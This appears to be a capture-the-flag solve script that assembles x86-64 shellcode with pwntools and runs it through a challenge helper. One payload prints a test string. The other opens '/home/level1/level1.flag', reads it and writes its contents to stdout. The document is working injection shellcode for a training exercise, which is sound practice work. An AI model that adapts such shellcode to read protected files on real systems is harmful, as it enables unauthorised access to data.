#!/usr/bin/env python3
import solve_flag


def asm_bytes(source):
    import subprocess
    return subprocess.check_output(
        ["python3", "-c", "from pwn import *; import sys; context.arch='amd64'; sys.stdout.buffer.write(asm(sys.stdin.read()))"],
        input=source.encode(),
    )


payloads = {
    "write_hi": r"""
        push 0x0a4948
        mov rsi, rsp
        mov edx, 3
        mov edi, 1
        mov eax, 1
        syscall
        xor edi, edi
        mov eax, 60
        syscall
    """,
    "open_guarded": r"""
        xor eax, eax
        push rax
        mov rbx, 0x67616c662e316c65
        push rbx
        mov rbx, 0x76656c2f316c6576
        push rbx
        mov rbx, 0x656c2f656d6f682f
        push rbx
        mov rdi, rsp
        xor esi, esi
        xor edx, edx
        mov eax, 2
        syscall
        test rax, rax
        jns opened
        push 0x0a444142
        mov rsi, rsp
        mov edx, 4
        mov edi, 1
        mov eax, 1
        syscall
        xor edi, edi
        mov eax, 60
        syscall
    opened:
        mov rdi, rax
        sub rsp, 0x200
        mov rsi, rsp
        mov edx, 0x200
        xor eax, eax
        syscall
        mov rdx, rax
        mov edi, 1
        mov eax, 1
        syscall
        xor edi, edi
        mov eax, 60
        syscall
    """,
}

for name, source in payloads.items():
    print(f"=== payload {name} ===")
    try:
        solve_flag.run(asm_bytes(source))
    except Exception as exc:
        print(f"{name} failed: {exc}")
